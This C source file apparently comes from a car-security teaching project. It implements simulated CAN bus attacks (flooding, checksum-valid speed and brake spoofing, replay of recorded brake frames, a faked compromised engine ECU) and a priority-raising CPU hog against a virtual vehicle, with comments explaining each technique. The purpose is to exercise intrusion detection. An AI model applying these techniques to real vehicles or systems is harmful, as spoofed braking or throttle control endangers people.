/*
 * attacker.c - simulated CAN attacks against the CANary car.
 *
 * Usage:
 *   attacker flood [seconds]               Denial of service: blast ID 0x000 frames
 *   attacker spoof speed [seconds]         Inject fake SPEED frames (200 km/h)
 *   attacker spoof brakes [seconds]        Inject fake BRAKES frames (brakes released)
 *   attacker replay [record_s] [delay_s]   Record real BRAKES traffic, replay it later
 *   attacker rogue-ecu [seconds]           Compromise the real engine ECU: it ignores
 *                                          the pedal and opens the throttle
 *   attacker hog [seconds] [threads]       CPU-hog: burn every CPU at the highest
 *                                          priority a normal user may use
 *
 * Default length is 10 seconds. Each mode copies a real-world technique:
 *
 * FLOOD: On real CAN, the lowest ID wins when two nodes talk at once, so ID
 *   0x000 beats everyone. An attacker sending 0x000 nonstop drowns out the
 *   real ECUs. Here it shows up as a huge jump in messages per second, and
 *   real messages arriving late or being dropped.
 *
 * SPOOF: The attacker knows the message format (DBC files leak, or get
 *   reverse-engineered), so it sends perfectly formatted frames, with a valid
 *   checksum, saying something false. It sends them faster than the real ECU,
 *   so receivers see the fake value most of the time. This is how the 2015
 *   Jeep hack worked.
 *
 * REPLAY: The attacker records genuine frames (for example, braking at a stop
 *   light) and plays them back later at the original pace. Every frame is a
 *   real one, so format checks pass, but the context is wrong: braking frames
 *   during highway cruising, with rolling counters that don't line up.
 *
 * ROGUE-ECU: The most dangerous case. Instead of injecting frames, the
 *   attacker has compromised a REAL ECU (here: the engine), for example with
 *   a malicious firmware update. The ECU keeps its normal identity, schedule,
 *   counters and checksums, but ignores the driver: throttle goes to 100%
 *   (unintended acceleration). Every rule-based detector passes it; only the
 *   LEARNED model notices that throttle no longer fits the pedal.
 *   (Simulated: we leave a note the engine ECU checks, see ecu_engine.c.)
 *
 * HOG: Sends no CAN frames at all, so a network IDS sees nothing. Compromised
 *   software (say, a hacked infotainment app) raises its own priority as high
 *   as a normal user is allowed and spins on every CPU. If the car's control
 *   software runs at ordinary priority, it no longer gets CPU time: ECUs miss
 *   their 10 ms deadlines and the car stops being controlled. The defence is
 *   not detection but the OS: QNX's real-time scheduler always runs the
 *   highest-priority ready thread, so car processes placed above the range a
 *   normal user can reach keep their timing no matter what the attacker does.
 */
#include <fcntl.h>
#include <pthread.h>
#include <sched.h>
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <unistd.h>

#include "car.h"

#define MAX_RECORD 4000

static int open_bus(int flags)
{
    int fd = open(VCAN_PATH, flags);
    if (fd == -1) {
        perror("attacker: open " VCAN_PATH " (is vcan running?)");
        exit(1);
    }
    return fd;
}

static void send_or_die(int fd, const vcan_frame_t *f, size_t n)
{
    if (write(fd, f, n * sizeof *f) != (ssize_t)(n * sizeof *f)) {
        perror("attacker: write");
        exit(1);
    }
}

/* ---------------- FLOOD ---------------- */

static void do_flood(double seconds)
{
    int fd = open_bus(O_WRONLY);
    vcan_frame_t batch[16];
    unsigned long sent = 0;

    printf("attacker: FLOOD with ID 0x000 for %.0f s\n", seconds);
    fflush(stdout);

    double start = mono_s();
    while (mono_s() - start < seconds) {
        for (int i = 0; i < 16; i++) {
            memset(&batch[i], 0, sizeof batch[i]);
            batch[i].id  = 0x000;
            batch[i].dlc = 8;
            for (int b = 0; b < 8; b++) {
                batch[i].data[b] = (uint8_t)rand();
            }
        }
        send_or_die(fd, batch, 16);
        sent += 16;
    }

    double took = mono_s() - start;
    printf("attacker: flood done, %lu frames in %.1f s (%.0f frames/s)\n",
           sent, took, sent / took);
    close(fd);
}

/* ---------------- SPOOF ---------------- */

static void do_spoof(const char *target, double seconds)
{
    int fd = open_bus(O_WRONLY);
    int speed_mode = strcmp(target, "speed") == 0;
    int period_ms  = speed_mode ? 10 : 5;   /* 2x faster than the real ECU */
    uint8_t ctr = 0;
    unsigned long sent = 0;

    if (speed_mode) {
        printf("attacker: SPOOF 0x%03X SPEED = 200 km/h every %d ms for %.0f s\n",
               ID_SPEED, period_ms, seconds);
    } else {
        printf("attacker: SPOOF 0x%03X BRAKES = released every %d ms for %.0f s\n",
               ID_BRAKES, period_ms, seconds);
    }
    fflush(stdout);

    struct timespec next;
    clock_gettime(CLOCK_MONOTONIC, &next);
    double start = mono_s();

    while (mono_s() - start < seconds) {
        vcan_frame_t f;
        memset(&f, 0, sizeof f);
        f.dlc = 8;
        if (speed_mode) {
            f.id = ID_SPEED;
            put_u16(&f.data[0], 200 * 100);  /* 200.00 km/h */
        } else {
            f.id = ID_BRAKES;
            f.data[0] = 0;                   /* no brake pressure */
            f.data[1] = 0;                   /* brake light off */
        }
        car_seal(&f, &ctr);                  /* valid checksum: a "smart" attacker */
        send_or_die(fd, &f, 1);
        sent++;

        ts_add_ms(&next, period_ms);
        clock_nanosleep(CLOCK_MONOTONIC, TIMER_ABSTIME, &next, NULL);
    }

    printf("attacker: spoof done, %lu fake frames sent\n", sent);
    close(fd);
}

/* ---------------- REPLAY ---------------- */

static void do_replay(double record_s, double delay_s)
{
    int fd = open_bus(O_RDWR);              /* read to record, write to replay */
    static vcan_frame_t rec[MAX_RECORD];
    int nrec = 0;
    vcan_frame_t buf[32];

    printf("attacker: REPLAY recording 0x%03X BRAKES for %.0f s...\n", ID_BRAKES, record_s);
    fflush(stdout);

    double start = mono_s();
    while (mono_s() - start < record_s && nrec < MAX_RECORD) {
        ssize_t got = read(fd, buf, sizeof buf);
        if (got <= 0) {
            perror("attacker: read");
            exit(1);
        }
        int n = (int)(got / (ssize_t)sizeof buf[0]);
        for (int i = 0; i < n && nrec < MAX_RECORD; i++) {
            if (buf[i].id == ID_BRAKES) {
                rec[nrec++] = buf[i];
            }
        }
    }

    if (nrec == 0) {
        printf("attacker: nothing recorded (are the ECUs running?)\n");
        close(fd);
        return;
    }

    int braking = 0;
    for (int i = 0; i < nrec; i++) {
        braking += rec[i].data[0] > 0;
    }
    printf("attacker: recorded %d frames (%d with brakes on). Waiting %.0f s...\n",
           nrec, braking, delay_s);
    fflush(stdout);

    struct timespec until;
    clock_gettime(CLOCK_MONOTONIC, &until);
    ts_add_ms(&until, (long)(delay_s * 1000));
    clock_nanosleep(CLOCK_MONOTONIC, TIMER_ABSTIME, &until, NULL);

    printf("attacker: replaying %d frames at the original pace\n", nrec);
    fflush(stdout);

    /* Keep the original spacing between frames, using the bus timestamps. */
    struct timespec t0;
    clock_gettime(CLOCK_MONOTONIC, &t0);
    for (int i = 0; i < nrec; i++) {
        uint64_t offset_ns = rec[i].ts_ns - rec[0].ts_ns;
        struct timespec at = t0;
        at.tv_sec  += (time_t)(offset_ns / 1000000000ull);
        at.tv_nsec += (long)(offset_ns % 1000000000ull);
        if (at.tv_nsec >= 1000000000L) {
            at.tv_nsec -= 1000000000L;
            at.tv_sec++;
        }
        clock_nanosleep(CLOCK_MONOTONIC, TIMER_ABSTIME, &at, NULL);
        send_or_die(fd, &rec[i], 1);        /* frame sent exactly as recorded */
    }

    printf("attacker: replay done\n");
    close(fd);
}

/* ---------------- ROGUE ECU ---------------- */

static void do_rogue(double seconds)
{
    FILE *fp = fopen("/tmp/canary_rogue", "w");
    if (fp == NULL) {
        perror("attacker: can't plant the rogue firmware note");
        exit(1);
    }
    /* end time on the real (calendar) clock: unlike the uptime clock it does
     * not restart from 0 when QNX reboots, so an old note can't come back */
    fprintf(fp, "%ld\n", (long)time(NULL) + (long)seconds);
    fclose(fp);
    printf("attacker: ROGUE ECU, the engine ECU is compromised for %.0f s: it ignores "
           "the pedal and opens the throttle (no fake frames, real sender)\n", seconds);
    fflush(stdout);
    struct timespec until;
    clock_gettime(CLOCK_MONOTONIC, &until);
    ts_add_ms(&until, (long)(seconds * 1000) + 200);
    clock_nanosleep(CLOCK_MONOTONIC, TIMER_ABSTIME, &until, NULL);
    printf("attacker: rogue ECU done\n");
}

/* ---------------- HOG ---------------- */

static double hog_until;

static void *hog_thread(void *arg)
{
    (void)arg;
    volatile unsigned long spin = 0;
    while (mono_s() < hog_until) {
        for (int i = 0; i < 100000; i++) {
            spin++;
        }
    }
    return NULL;
}

/* Raise the calling thread as high as this user is allowed (try 63 down). */
static int raise_priority(void)
{
    for (int prio = 63; prio > 10; prio--) {
        struct sched_param sp = { .sched_priority = prio };
        if (pthread_setschedparam(pthread_self(), SCHED_RR, &sp) == 0) {
            return prio;
        }
    }
    return my_priority();
}

static void do_hog(double seconds, int nthreads)
{
    if (nthreads <= 0) {
        long n = sysconf(_SC_NPROCESSORS_ONLN);
        nthreads = n > 0 ? (int)n : 2;
    }
    if (nthreads > 64) {
        nthreads = 64;
    }

    int prio = raise_priority();    /* new threads inherit this priority */
    printf("attacker: CPU HOG, %d spinning threads at priority %d for %.0f s "
           "(no CAN frames sent)\n", nthreads, prio, seconds);
    fflush(stdout);

    hog_until = mono_s() + seconds;
    pthread_t th[64];
    int started = 0;
    for (int i = 0; i < nthreads; i++) {
        if (pthread_create(&th[i], NULL, hog_thread, NULL) == 0) {
            started++;
        }
    }
    for (int i = 0; i < started; i++) {
        pthread_join(th[i], NULL);
    }
    printf("attacker: hog done (%d threads ran)\n", started);
}

/* ---------------- main ---------------- */

static void usage(const char *prog)
{
    fprintf(stderr,
            "usage:\n"
            "  %s flood [seconds]\n"
            "  %s spoof speed|brakes [seconds]\n"
            "  %s replay [record_s] [delay_s]\n"
            "  %s rogue-ecu [seconds]\n"
            "  %s hog [seconds] [threads]\n",
            prog, prog, prog, prog, prog);
}

int main(int argc, char **argv)
{
    srand((unsigned)mono_s());

    if (argc < 2) {
        usage(argv[0]);
        return 2;
    }

    if (strcmp(argv[1], "flood") == 0) {
        do_flood(argc > 2 ? atof(argv[2]) : 10.0);
    } else if (strcmp(argv[1], "spoof") == 0) {
        if (argc < 3 || (strcmp(argv[2], "speed") != 0 && strcmp(argv[2], "brakes") != 0)) {
            usage(argv[0]);
            return 2;
        }
        do_spoof(argv[2], argc > 3 ? atof(argv[3]) : 10.0);
    } else if (strcmp(argv[1], "replay") == 0) {
        do_replay(argc > 2 ? atof(argv[2]) : 5.0, argc > 3 ? atof(argv[3]) : 10.0);
    } else if (strcmp(argv[1], "rogue-ecu") == 0) {
        do_rogue(argc > 2 ? atof(argv[2]) : 10.0);
    } else if (strcmp(argv[1], "hog") == 0) {
        do_hog(argc > 2 ? atof(argv[2]) : 10.0, argc > 3 ? atoi(argv[3]) : 0);
    } else {
        usage(argv[0]);
        return 2;
    }
    return 0;
}
